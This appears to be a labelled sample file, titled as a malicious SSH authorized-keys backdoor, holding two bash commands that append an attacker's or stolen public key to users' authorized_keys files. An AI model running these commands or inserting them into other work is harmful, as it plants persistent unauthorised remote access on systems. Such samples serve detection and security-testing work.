---
name: Malicious SSH Authorized Keys Backdoor
---
```bash
echo "ssh-ed25519 AAAAC3NzaC1lZDI1 attacker@evil" >> ~/.ssh/authorized_keys
cat stolen.pub | tee -a /home/user/.ssh/authorized_keys
```
